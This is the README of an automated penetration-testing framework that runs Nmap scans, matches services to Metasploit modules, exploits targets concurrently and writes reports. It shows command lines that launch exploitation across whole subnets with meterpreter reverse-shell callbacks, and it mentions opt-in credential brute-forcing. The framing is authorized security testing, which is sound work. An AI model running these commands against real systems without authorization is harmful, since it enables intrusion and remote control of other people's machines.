# AutoPentest

An automated penetration testing framework that runs an end-to-end assessment
against a target you specify:

1. **Reconnaissance** — Nmap (`-sV` service/version detection + NSE `vulners`/`vuln` scripts) identifies open ports, services, and vulnerability findings.
2. **Exploit selection** — a curated rule table maps each detected service/banner to applicable Metasploit modules (extensible with your own rules).
3. **Exploitation** — matched modules run against the target through the Metasploit RPC API, concurrently, with payload callbacks and session polling.
4. **Reporting** — a remediation-oriented report in HTML, JSON, and Markdown: target info, open ports/services, vulnerabilities, exploits attempted + sessions gained, and recommendations.

> **⚠️ Authorization.** This framework performs *active exploitation*. Use it
> only against systems you own or have explicit written permission to test.
> Unauthorized scanning or exploitation is illegal in most jurisdictions.

---

## Requirements

- Python 3.9+
- [Nmap](https://nmap.org/) installed on the host running the scanner
- [Metasploit Framework](https://www.metasploit.com/) with the RPC server running
- Python libraries (see [requirements.txt](requirements.txt)). Install into a
  virtualenv (recommended):

```bash
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
```

Then run the CLI with `./.venv/bin/python -m pentest_framework ...` (or activate
`.venv` first). The framework supports the maintained
[`pymetasploit3`](https://github.com/DanMcInerney/pymetasploit3) RPC client; the
legacy `msfrpc` package is unmaintained and no longer on PyPI.

### Start the Metasploit RPC server

```bash
# One-shot daemon (listens on 127.0.0.1:55553, user 'msf'):
msfrpcd -P <password> -U msf -a 127.0.0.1 -S

# Or, inside msfconsole:
msfconsole
msf > load msgrpc Pass=<password>
```

`msfrpcd` enables TLS by default, while the default config has `"ssl": false`
— the `-S` flag disables TLS to match. If you prefer TLS, start `msfrpcd`
without `-S` and run the CLI with `--msf-ssl` (or set `"ssl": true` in the
config). Pass the same password to the CLI with `--msf-pass <password>`.

---

## Quick start

### One command: `./start.sh <target>`

Starts the Metasploit RPC daemon if it isn't already running, waits for it to
listen, then runs the assessment — the full pipeline in one shot:

```bash
./start.sh 10.0.0.5
./start.sh scanme.example.org --no-exploits
MSF_PASS=s3cr3t ./start.sh 10.0.0.5 --yes
```

(`MSF_PASS` is required and must match the password the daemon was started with; the runner no longer uses a weak built-in default. Other
options: `MSF_HOST`, `MSF_PORT`, `MSF_USER`, `RPC_WAIT`, `MSF_SSL=1`.)

### Manual

```bash
# Full assessment (scan -> exploit -> report). The CLI asks you to confirm authorization.
python -m pentest_framework scanme.example.org

# Zero-interaction mode (you have already confirmed authorization):
python -m pentest_framework scanme.example.org --yes

# Reconnaissance only:
python -m pentest_framework 10.0.0.5 --no-exploits

# Multiple targets / CIDR + custom options:
python -m pentest_framework 10.0.0.0/24 10.0.1.10 \
    --msf-pass s3cr3t --callback-host 10.0.0.2 --payload meterpreter/reverse_tcp
```

Reports are written to `reports/<target>.html|json|md` (change with `-o`).

### Exploitation options

- `--no-exploits` — scan and report only.
- `--allow-auxiliary` — also run auxiliary modules (credential brute-force, login scanners). Off by default because they are noisy and slow.
- `--max-parallel N` — concurrent module attempts (default 3).
- `--callback-host / --callback-port / --payload` — your LHOST/LPORT and payload for reverse sessions (defaults: `127.0.0.1:4444`, `meterpreter/reverse_tcp`).

---

## Configuration

All settings live in [config/default.json](config/default.json). Override any
subset with your own JSON file and pass it via `--config`; CLI flags take
precedence over everything.

```jsonc
{
  "scan":   { "arguments": "-sV -Pn --version-light -T4", "vuln_scripts": true, "timeout_seconds": 300 },
  "metasploit": {
    "rpc_host": "127.0.0.1", "rpc_port": 55553, "user": "msf", "password": "",
    "ssl": false,
    "callback_host": "127.0.0.1", "callback_port": 4444,
    "payload": "meterpreter/reverse_tcp",
    "module_timeout_seconds": 120, "session_wait_seconds": 45
  },
  "exploitation": { "enabled": true, "max_parallel": 3, "allow_auxiliary": false, "custom_mapping_file": "" },
  "report": { "output_dir": "reports", "formats": ["html", "json", "markdown"], "company_name": "...", "pentester": "..." },
  "logging": { "level": "INFO", "file": "logs/pentest.log" }
}
```

## Custom exploit selection rules

Service → module matching is rule-based (see `DEFAULT_MAPPING` in
`pentest_framework/exploit_matcher.py`). Add your own rules with a JSON file
(`--custom-mapping rules.json`). Rules with the same `module` path override the
built-in rule; new modules are appended.

```json
[
  {
    "module": "exploit/multi/http/my_webapp_rce",
    "services": ["http", "https"],
    "ports": [80, 443, 8080],
    "banner": ["mywebapp"],
    "module_type": "exploit",
    "description": "MyWebApp pre-auth RCE",
    "options": { "TARGETURI": "/rpc" }
  }
]
```

- `banner` (optional): the rule only fires when the Nmap product/version/banner
  contains one of these strings, and such rules rank above plain port matches.
- `options` (optional): extra datastore values merged into the module's options.
  `RHOSTS`/`RPORT` are always set automatically.

## Architecture

```
pentest_framework/
├── cli.py            CLI entry point (also `python -m pentest_framework`)
├── runner.py         orchestrates scan -> match -> exploit -> report
├── scanner.py        Nmap wrapper + NSE vulnerability parsing
├── exploit_matcher.py  service/banner -> Metasploit module rules
├── metasploit.py     msfrpc client + concurrent exploitation engine
├── report.py         HTML/JSON/Markdown reports + recommendations
├── config.py         layered config (defaults < file < CLI)
├── models.py         shared dataclasses
└── logging_setup.py  console + rotating file logging
```

Design notes:

- **Lazy imports** of `nmap` and `msfrpc` mean the framework and its tests run
  without those tools installed.
- **Per-thread RPC clients** — the parallel engine gives each worker its own
  authenticated `msfrpc` connection (the RPC transport is not thread-safe).
- **Session polling** — `module.execute` starts a job; the engine then polls
  `session.list` for a *new* session id and reports it as the exploit result.
- **Safe by default** — auxiliary/credential modules are opt-in, the CLI
  requires an authorization confirmation (or `--yes`), and report filenames are
  sanitized.

## Testing

The test suite fakes both `nmap` and `msfrpc` — no tools needed:

```bash
python3 -m unittest discover -s tests -t . -v
```

Generate a sample report without any live target:

```bash
python3 examples/generate_sample_report.py
# -> reports/sample_report.html|json|md
```

## Limitations & production considerations

- `module.execute` supports a subset of modules; interactive/`check`-heavy
  modules may need a console-based runner instead.
- Exploit *success* is measured by session creation. Some exploits open a
  session only under specific payload/arch combinations — tune `payload`,
  `callback_host`, and module options per engagement.
- The shipped rule table is a starting point, not a substitute for manual
  validation. Extend `custom_mapping_file` with target-specific rules.
- Consider adding Nessus/OpenVAS imports, timing jitter, and a pause/resume
  pipeline for very large engagements.
